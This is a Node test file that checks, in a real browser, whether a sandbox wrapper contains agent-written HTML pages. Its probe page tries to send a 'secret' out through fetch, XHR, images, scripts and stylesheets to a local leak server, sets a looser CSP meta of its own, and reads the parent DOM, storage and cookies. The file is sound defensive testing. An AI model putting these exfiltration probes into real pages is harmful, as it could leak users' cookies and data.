import assert from "node:assert/strict";
import { createServer } from "node:http";
import { createRequire } from "node:module";
import test from "node:test";

import {
  VISUAL_HTML_SANDBOX,
  VISUAL_HTML_SIZE_MESSAGE,
  buildVisualHtmlDocument,
} from "../app/components/console/visual/visual-html-document.ts";

const chromeExecutable = process.env.HSM_CHROME_EXECUTABLE;
const requireFromConsole = createRequire(new URL("../package.json", import.meta.url));
const { chromium } = requireFromConsole("playwright");

const THEME = { scheme: "light", tokens: { background: "#ffffff", foreground: "#1b1a17" } };

/**
 * Containment proof for ```viz-html pages in a real browser. A local server
 * counts every request to /leak/*; the agent page tries each way out it has
 * (fetch, XHR, image, stylesheet, script, a looser CSP meta of its own) plus
 * the console's DOM and storage. The positive control loads the same page
 * without our wrapper and must leak, so a silent harness cannot pass.
 */
function agentPage(origin) {
  return `
<meta http-equiv="Content-Security-Policy" content="default-src * 'unsafe-inline'">
<link rel="stylesheet" href="${origin}/leak/css">
<script src="${origin}/leak/script"></script>
<img src="${origin}/leak/img">
<h1 style="color: var(--viz-foreground)">Mockup</h1>
<script>
  const report = {};
  try { report.parentTitle = parent.document.title; } catch { report.parentTitle = "blocked"; }
  try { report.storage = localStorage.length; } catch { report.storage = "blocked"; }
  try { report.cookie = document.cookie; } catch { report.cookie = "blocked"; }
  fetch("${origin}/leak/fetch?d=secret").catch(() => {});
  try { const xhr = new XMLHttpRequest(); xhr.open("GET", "${origin}/leak/xhr"); xhr.send(); } catch {}
  new Image().src = "${origin}/leak/image-js";
  setTimeout(() => parent.postMessage({ type: "probe", report }, "*"), 400);
</script>`;
}

async function withServer(run) {
  const hits = [];
  let hostPage = "";
  const server = createServer((request, response) => {
    if (request.url?.startsWith("/leak/")) {
      hits.push(request.url);
      response.writeHead(200, { "access-control-allow-origin": "*", "content-type": "text/plain" });
      response.end("ok");
      return;
    }
    response.writeHead(200, { "content-type": "text/html" });
    response.end(hostPage);
  });
  await new Promise((resolve) => server.listen(0, "127.0.0.1", resolve));
  const origin = `http://127.0.0.1:${server.address().port}`;
  try {
    return await run({ origin, hits, setHostPage: (html) => (hostPage = html) });
  } finally {
    await new Promise((resolve) => server.close(resolve));
  }
}

// The console's frame attributes, verbatim, around a given srcdoc.
function hostPageFor(srcdoc) {
  return `<!doctype html><title>console</title><script>
    window.__messages = [];
    addEventListener("message", (event) => window.__messages.push(event.data));
  </script>
  <iframe id="frame" sandbox="${VISUAL_HTML_SANDBOX}" referrerpolicy="no-referrer" allow=""></iframe>
  <script>document.getElementById("frame").srcdoc = ${JSON.stringify(srcdoc).replaceAll("<", "\\u003c")};</script>`;
}

async function runPage(browser, origin, setHostPage, srcdoc) {
  setHostPage(hostPageFor(srcdoc));
  const page = await browser.newPage();
  const consoleLines = [];
  page.on("console", (message) => consoleLines.push(`${message.type()}: ${message.text()}`));
  page.on("pageerror", (error) => consoleLines.push(`pageerror: ${error.message}`));
  try {
    await page.goto(`${origin}/`);
    await page
      .waitForFunction(() => window.__messages.some((message) => message?.type === "probe"), null, { timeout: 10_000 })
      .catch((error) => {
        throw new Error(`no probe message; console:\n${consoleLines.join("\n")}`, { cause: error });
      });
    // Give stragglers (stylesheet, script, images) time to reach the server.
    await page.waitForTimeout(500);
    return await page.evaluate(() => window.__messages);
  } finally {
    await page.close();
  }
}

test("browser: a viz-html page cannot reach the network, the console DOM, or its storage", {
  skip: !chromeExecutable && "set HSM_CHROME_EXECUTABLE to run",
  timeout: 60_000,
}, async () => {
  const browser = await chromium.launch({ headless: true, executablePath: chromeExecutable, timeout: 15_000 });
  try {
    await withServer(async ({ origin, hits, setHostPage }) => {
      // Positive control: same page, no wrapper. The harness must see leaks.
      await runPage(browser, origin, setHostPage, agentPage(origin));
      assert.ok(hits.length >= 3, `control page should leak through the server, saw ${JSON.stringify(hits)}`);
      hits.length = 0;

      const built = buildVisualHtmlDocument(agentPage(origin), THEME);
      assert.equal(built.ok, true);
      const messages = await runPage(browser, origin, setHostPage, built.document);

      assert.deepEqual(hits, [], "no request left the sandboxed page");
      const probe = messages.find((message) => message?.type === "probe");
      assert.equal(probe.report.parentTitle, "blocked", "console DOM is out of reach");
      assert.equal(probe.report.storage, "blocked", "console storage is out of reach");
      assert.equal(probe.report.cookie, "blocked", "console cookies are out of reach");
      const sizes = messages.filter((message) => message?.type === VISUAL_HTML_SIZE_MESSAGE);
      // A heading plus padding is well under the frame's default 150px; a
      // reading pinned to the frame height would let frames grow but never shrink.
      assert.ok(
        sizes.length > 0 && sizes.every((size) => size.height > 20 && size.height < 150),
        `the frame bridge reports content height: ${JSON.stringify(messages)}`,
      );
    });
  } finally {
    await browser.close();
  }
});
